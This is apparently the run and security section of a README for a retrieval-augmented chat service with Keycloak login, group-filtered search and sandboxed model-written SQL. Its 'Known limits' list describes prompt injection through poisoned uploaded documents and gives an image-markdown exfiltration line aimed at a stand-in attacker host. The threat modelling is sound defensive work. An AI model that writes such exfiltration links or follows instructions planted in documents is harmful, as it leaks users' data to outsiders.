## Run

Start the services (Qdrant, Postgres, Redis, Keycloak), then the API and the ingestion worker:

```bash
docker compose up -d
uv run uvicorn ai_learning_project.api.app:app --env-file .env --host 127.0.0.1 --port 8011
uv run --env-file .env python -m ai_learning_project.worker
```

Swagger UI: http://localhost:8011/docs. Keycloak setup: [docs/keycloak.md](docs/keycloak.md).

## Security

- Login is Keycloak (OIDC, PKCE). Each search and each table lookup is filtered by the caller's groups; the filter is applied in the tool code from the verified token, not by the model.
- Upload and delete need the `rag-admin` role. Uploads and deletes are written to an audit log.
- Limits: message 2000 characters, upload 50 MB, 30 requests per minute per user, model-written SQL capped at 1 GB RAM, 2 threads and 10 s.
- Model-written SQL: one SELECT/WITH only, run on a throwaway in-memory copy with file access off. A regex guard rejects anything else, and the sandbox contains what the regex misses.
- Services listen on localhost only; secrets live in a gitignored `.env`.

### Known limits

- **Image markdown exfiltration:** the model can write `![x](http://attacker/?q=...)` if a document tells it to. The UI never loads remote images; the API output is not safe to render elsewhere without the same rule.
- **Hostile text in an uploaded document:** only admins upload, but a poisoned document can still steer answers about itself. There is no input filter or guard model: it is bypassable and adds latency.
- **Wrong answers:** every cited quote is checked against the source text, so an invented quote is rejected. A real quote used to support a wrong conclusion is not caught.
- **"List all documents":** chat answers from similarity search over chunks, so a list would look complete and not be. Use the documents panel.

### Local deployment

Embeddings and the reranker run locally (`bge-small-en-v1.5`, `bge-reranker-base`), on CPU or GPU. All LLM calls go to OpenRouter, so no GPU is needed for the models.
